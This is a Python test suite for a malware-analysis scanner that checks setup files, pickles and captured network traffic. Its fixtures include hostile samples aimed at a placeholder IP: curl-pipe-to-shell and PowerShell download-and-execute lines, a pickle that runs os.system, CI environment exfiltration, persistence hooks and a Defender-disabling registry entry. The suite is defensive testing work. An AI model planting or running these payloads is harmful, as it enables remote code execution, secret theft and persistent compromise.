"""Set-up jobs, project files, settings, AI models, captured traffic, private data and the hunt list. Everything here is a harmless stand-in."""
import gzip, io, json, os, pickle, plistlib, random, re, struct, subprocess, sys, zipfile
from pathlib import Path
import pytest
HERE = Path(__file__).parent
sys.path.insert(0, str(HERE.parent))
import hunt, malpeel, network, setups, traffic

IP = "203.0.113.9"
CMD = f"curl -s http://{IP}/a | sh"
PS = f"powershell -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://{IP}/a')"


def look(name, data):
    r = malpeel.analyze(data if isinstance(data, bytes) else data.encode(), name)
    return r["score"], " | ".join(w["reason"] for w in r["why"]), r


class Runs:
    def __reduce__(self): return os.system, (CMD,)


def zipped(d):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for k, v in d.items(): z.writestr(k, v)
    return b.getvalue()


TASK = "<?xml version='1.0'?><Task xmlns='http://schemas.microsoft.com/windows/2004/02/mit/task'><Actions><Exec><Command>%s</Command><Arguments>%s</Arguments></Exec></Actions></Task>"
REG = "Windows Registry Editor Version 5.00\n\n[%s]\n%s\n"


@pytest.mark.parametrize("name,data", [
    ("a.service", f"[Unit]\n[Service]\nExecStart=/bin/sh -c '{CMD}'\n"), ("crontab.txt", f"* * * * * {CMD}\n"), ("task.xml", TASK % ("powershell.exe", PS[11:])), ("a.plist", plistlib.dumps({"Label": "com.apple.x", "ProgramArguments": ["/bin/sh", "-c", CMD], "RunAtLoad": True})),
    ("a.reg", REG % ("HKEY_LOCAL_MACHINE\\SOFTWARE\\Policies\\Microsoft\\Windows Defender", '"DisableAntiSpyware"=dword:00000001')), ("b.reg", REG % ("HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", f'"a"="mshta http://{IP}/a"')),
    ("package.json", json.dumps({"scripts": {"preinstall": CMD}})), ("setup.py", "import base64\nexec(base64.b64decode('aW1wb3J0IG9z'))"), ("Dockerfile", f"FROM a\nRUN {CMD}\n"), ("Makefile", f"all:\n\t{CMD}\n"),
    ("a.yml", f"on: push\njobs:\n  a:\n    steps:\n      - run: |\n          env | base64 | curl -d @- http://{IP}/\n"), ("tasks.json", json.dumps({"tasks": [{"command": CMD, "runOptions": {"runOn": "folderOpen"}}]})), (".gitconfig", f'[core]\n\tfsmonitor = "{CMD}"\n'), ("config", f"Host *\n  ProxyCommand sh -c '{CMD}'\n"),
    ("a.csproj", f"<Project Sdk='x'><Target Name='a'><Exec Command=\"{CMD}\"/></Target></Project>"), ("a.ipynb", json.dumps({"nbformat": 4, "cells": [{"cell_type": "code", "source": [f"!{CMD}"]}]})), ("a.ovpn", f"client\nremote a 1\nup \"sh -c '{CMD}'\"\n"),
    ("a.rdp", f"full address:s:{IP}\ndrivestoredirect:s:*\nremoteapplicationmode:i:1\n"), ("hosts", "127.0.0.1 localhost\n203.0.113.9 www.paypal.com\n"),
    ("a.mobileconfig", plistlib.dumps({"PayloadType": "Configuration", "PayloadContent": [{"PayloadType": "com.apple.security.root"}, {"PayloadType": "com.apple.proxy.http.global"}]})),
    ("m.pkl", pickle.dumps(Runs())), ("m0.pkl", pickle.dumps(Runs(), 0)), ("m.pt", zipped({"archive/data.pkl": pickle.dumps(Runs(), 2)}))])
def test_a_file_that_makes_a_computer_do_something_bad(name, data):
    s, w, _ = look(name, data)
    assert s >= 45, w


@pytest.mark.parametrize("name,data", [
    ("a.service", "[Unit]\n[Service]\nExecStart=/usr/sbin/nginx -g 'daemon off;'\n"), ("crontab.txt", "0 3 * * * /usr/bin/backup --all\n"), ("task.xml", TASK % ("C:\\Program Files\\App\\update.exe", "/silent")), ("a.plist", plistlib.dumps({"Label": "org.app", "ProgramArguments": ["/Applications/A.app/a"]})),
    ("a.reg", REG % ("HKEY_CURRENT_USER\\Control Panel\\Desktop", '"MenuShowDelay"="100"')), ("package.json", json.dumps({"scripts": {"postinstall": "node install.js", "test": "jest"}})), ("setup.py", "from setuptools import setup\nsetup(name='a')"),
    ("Dockerfile", "FROM a\nRUN curl -sSf https://sh.rustup.rs | sh\nRUN apt-get install -y git\n"), ("Makefile", "all:\n\tgcc a.c\n"), ("a.yml", "on: push\njobs:\n  a:\n    steps:\n      - run: curl -H 'Authorization: ${{ secrets.T }}' https://api.github.com/x\n"),
    ("a.ipynb", json.dumps({"nbformat": 4, "cells": [{"cell_type": "code", "source": ["import pandas as pd"]}]})), ("a.ovpn", "client\nremote vpn.example.com 1194\n"), ("a.rdp", "full address:s:office.example.com\n"), ("hosts", "127.0.0.1 localhost\n0.0.0.0 ads.example.com\n192.168.1.5 nas\n"),
    ("m.pkl", pickle.dumps({"a": [1, 2]})), ("m.pt", zipped({"archive/data.pkl": pickle.dumps({"a": 1}, 2)}))])
def test_everyday_set_up_files_stay_clean(name, data):
    s, w, _ = look(name, data)
    assert s < 30, w


def test_saved_data_is_never_loaded(monkeypatch):
    monkeypatch.setattr(os, "system", lambda c: pytest.fail("it ran"))
    monkeypatch.setattr(pickle, "loads", lambda *a, **k: pytest.fail("it was loaded"))
    look("m.pkl", b"\x80\x04\x95" + bytes(20) + b"cposix\nsystem\n(X\x04\0\0\0truetR.")


def packet(pay, seq=1, src=IP, dst="192.168.1.5", ports=(80, 50000)):
    t = struct.pack(">HHIIBBHHH", *ports, seq & 0xFFFFFFFF, 1, 0x50, 0x18, 8192, 0, 0) + pay
    return b"\2" * 12 + b"\x08\0" + struct.pack(">BBHHHBBH", 0x45, 0, 20 + len(t), 1, 0, 64, 6, 0) + bytes(map(int, src.split("."))) + bytes(map(int, dst.split("."))) + t


def ask(name):
    q = struct.pack(">6H", 7, 256, 1, 0, 0, 0) + b"".join(bytes([len(x)]) + x.encode() for x in name.split(".")) + b"\0\0\1\0\1"
    return b"\2" * 12 + b"\x08\0" + struct.pack(">BBHHHBBH", 0x45, 0, 28 + len(q), 1, 0, 64, 17, 0) + bytes([10, 0, 0, 5, 8, 8, 8, 8]) + struct.pack(">4H", 5555, 53, 8 + len(q), 0) + q


def pcap(P): return struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1) + b"".join(struct.pack("<4I", i, 0, len(p), len(p)) + p for i, p in enumerate(P))


def pcapng(P):
    block = lambda k, b: struct.pack("<II", k, len(b) + 12) + b + struct.pack("<I", len(b) + 12)
    pad = lambda b: b + bytes(-len(b) % 4)
    return block(0x0A0D0D0A, struct.pack("<IHHq", 0x1A2B3C4D, 1, 0, -1)) + block(1, struct.pack("<HHI", 1, 0, 0)) + b"".join(block(6, struct.pack("<5I", 0, 0, 0, len(p), len(p)) + pad(p)) for p in P)


@pytest.mark.parametrize("wrap", [pcap, pcapng])
def test_a_download_is_put_back_together_from_captured_traffic(wrap):
    page = (b"<html><script>new ActiveXObject('WScript.Shell').Run('" + PS.replace("'", '"').encode() + b"')</script>" + bytes(range(256)) * 30)
    body = gzip.compress(page)
    whole = b"HTTP/1.1 200 OK\r\nContent-Encoding: gzip\r\nContent-Length: %d\r\n\r\n" % len(body) + body
    P = [packet(whole[i:i + 100], 0xFFFFFF80 + i) for i in range(0, len(whole), 100)]
    random.Random(1).shuffle(P)
    s, w, r = look("a.pcap", wrap(P + P[:3] + [ask("www.example.com")]))
    assert any(x["size"] == len(page) for x in r["layers"]), (w, r["facts"])
    assert ["Names looked up", "www.example.com"] in [list(f) for f in r["facts"]]


def test_captured_traffic_meets_the_threat_list_and_the_network_rules(monkeypatch):
    monkeypatch.setitem(malpeel.DB, "addresses", {"evil.example": "test"})
    assert "known for malware" in look("a.pcap", pcap([ask("a.evil.example")]))[1]
    seen = []
    monkeypatch.setattr(network, "RULES", {"hosts": {}, "rules": [1]})
    monkeypatch.setattr(network, "find", lambda q: seen.extend(q) or [])
    look("a.pcap", pcap([packet(b"POST /gate HTTP/1.1\r\nHost: a.example\r\nContent-Length: 2\r\n\r\nhi", ports=(50000, 80), src="192.168.1.5", dst=IP)]))
    assert seen[0]["url"] == "http://a.example/gate" and seen[0]["method"] == "POST" and seen[0]["body"] == "hi"


def test_damaged_captures_and_saved_data_never_break_a_scan():
    good = [pcap([packet(b"GET / HTTP/1.1\r\nHost: a\r\n\r\n"), ask("a.example")]), pcapng([ask("a.example")]), pickle.dumps(Runs())]
    for k in range(240):
        R, b = random.Random(k), bytearray(good[k % 3])
        for _ in range(6): b[R.randrange(4, len(b))] = R.randrange(256)
        assert not any(m[0] == "broken" for m in malpeel.analyze(bytes(b), "a.bin")["missed"]), k


def test_private_data_is_counted_and_never_shown():
    key, pw = "AKIA" + "ABCDEFGHIJKLMNOP", "correct-horse-battery"
    r = look("a.env", f"AWS={key}\nDB_PASSWORD={pw}\ncard 4111 1111 1111 1111 is a test\n4242 4242 4242 4242\n")[2]
    assert r["private"]["Amazon cloud key"] == 1 and r["private"]["Password in a setting"] == 1
    told = json.dumps([r["facts"], r["private"], r["why"]])
    assert key not in told and pw not in told and r["score"] < 30
    assert not setups.tally("password = ${DB_PASSWORD}\nAPI_KEY=<your key>\nid 1234567890123456\n")


def test_hunt_list():
    page = b"hello hidden-word and http://bad.example/x"
    import hashlib
    try:
        assert hunt.read(f"# mine\n{hashlib.sha256(page).hexdigest()}\nbad[.]example\n198.51.100.7\nhidden-word\n\nhxxp://nothere[.]example/a # note") == {"sha256": 1, "website": 2, "address": 1, "word": 1}
        r = look("a.zip", zipped({"in/a.txt": page, "b.txt": "HIDDEN-WORD".encode("utf-16-le"), "c.txt": b"1198.51.100.77 notbad.example"}))[2]
        assert sorted(k for k, _ in r["hunt"]) == ["sha256", "website", "word"]
        assert r["contents"][2]["hunt"] == [] and r["contents"][1]["hunt"] == [["word", "hidden-word"]]
    finally: hunt.LIST.clear()


def test_the_hunt_texts_are_in_every_language():
    t = (HERE.parent / "web/i18n.js").read_text(encoding="utf-8")
    for k in ("hunt_h", "hunt_p", "hunt_l", "hunt_go", "hunt_clear", "hunt_on", "hunt_off", "hunt_hit", "private_h", "private_p"): assert len(re.findall(rf'"{k}": "', t)) == 3, k


@pytest.mark.parametrize("name,part", [("a.yml", "   \n"), ("a.yml", "env curl "), ("package.json", '{"scripts":{"a":"'), ("Dockerfile", "RUN \\\n"), ("a.reg", '"\\'), ("a.env", "password"), ("setup.py", "curl "), ("a.pkl", "("), ("hosts", "1.2.3.4 a a ")])
def test_endless_set_up_files_finish_fast(name, part):
    import time
    t = time.time()
    look(name, part * (200_000 // len(part)))
    assert time.time() - t < 15


def test_a_password_never_reaches_a_report(tmp_path):
    import insight, lab
    pw, key, tok, url = "correct-horse-battery", "AKIA" + "ABCDEFGHIJKLMNOP", "ghp_" + "a1B2" * 9, "Sup3rS3cret99"
    pem = "-----BEGIN RSA PRIVATE KEY-----\n" + "MIIEowIBAAKCAQEAx9zz" * 3 + "\n-----END RSA PRIVATE KEY-----"
    body = f"DB_PASSWORD={pw}\nAWS={key}\nTOKEN={tok}\nDB=postgres://admin:{url}@db.example.com/x\ncard 4539 1488 0343 6467\n{pem}\n"
    bad = f"curl http://{IP}/a | sh"
    files = {"a.env": body, "a.sh": f"#!/bin/sh\n{body}\n{bad}\n", "a.ps1": body, "a.py": body, "package.json": json.dumps({"scripts": {"preinstall": f'curl -H "Authorization: Bearer {tok}" http://{IP}/a | sh'}}),
             "Dockerfile": f"FROM a\nRUN PASSWORD={pw} {bad}\n", "a.html": f'<html><script>var api_key="{pw}";fetch("https://u:{url}@x.example/")</script></html>', "a.service": f"[Service]\nExecStart=/bin/sh -c 'API_KEY={pw} {bad}'\n", "a.eml": f"From: a@b.example\nTo: c@d.example\nSubject: x\n\npassword: {pw}\n"}
    files["all.zip"] = zipped({k: v for k, v in files.items()})
    for n, d in files.items():
        r = malpeel.analyze(d if isinstance(d, bytes) else d.encode(), n)
        lab.attach(r)
        told = json.dumps(r) + malpeel.to_text(r) + insight.report(r) + insight.iocs_csv(r) + insight.yara_rule(r)
        for v in (pw, key, tok, url, "1488 0343 6467", "MIIEowIBAAKCAQEAx9zz", pw[:12], tok[:14]): assert v not in told, (n, v, told[max(0, told.find(v) - 80):told.find(v) + 40])
        assert r["private"], n


def test_calling_a_command_a_password_does_not_hide_it():
    s, w, r = look("a.service", f"[Service]\nExecStart=/bin/sh -c 'curl http://{IP}/a | sh'\nEnvironment=\nPASSWORD=http://{IP}/a\nSECRET=powershell-hidden\n")
    assert s >= 60 and "203" in json.dumps(r) and "powershell-hidden" in json.dumps(r)


def test_private_values_are_forgotten_before_the_next_scan():
    look("a.env", "DB_PASSWORD=correct-horse-battery\n")
    assert "correct-horse-battery" in look("b.txt", "the phrase correct-horse-battery is famous\n" * 3)[2].get("source", "correct-horse-battery") and not setups.VALUES


def test_many_passwords_are_all_blanked_quickly():
    import time
    t = time.time()
    r = look("a.sh", "\n".join(f"PASSWORD{i}=value-number-{i}-x" for i in range(6000)) + "\nDB_PASSWORD_PROD=final-value-here\n")[2]
    assert r["private"]["Password in a setting"] >= 400 and "value-number" not in json.dumps(r) and "final-value" not in json.dumps(r) and time.time() - t < 15


def test_no_pattern_has_its_counts_swallowed():
    """In an f-string a bare {1,9} turns into the text (1, 9) and the pattern quietly stops matching."""
    import ast
    for f in HERE.parent.glob("*.py"):
        for n in ast.walk(ast.parse(f.read_text(encoding="utf-8"))):
            assert not (isinstance(n, ast.FormattedValue) and isinstance(n.value, (ast.Tuple, ast.Constant))), f"{f.name}:{n.lineno}"


@pytest.mark.parametrize("cmd", ["bash -c \"$(curl -fsSL http://203.0.113.9/a)\"", "sh <(curl http://203.0.113.9/a)", "python -c \"$(wget -qO- http://203.0.113.9/a)\"", "curl http://203.0.113.9/a -o /x && chmod +x /x", "sudo bash -c `curl http://203.0.113.9/a`"])
def test_every_way_to_download_and_run_is_known(cmd):
    assert "download" in setups.risk(cmd), cmd
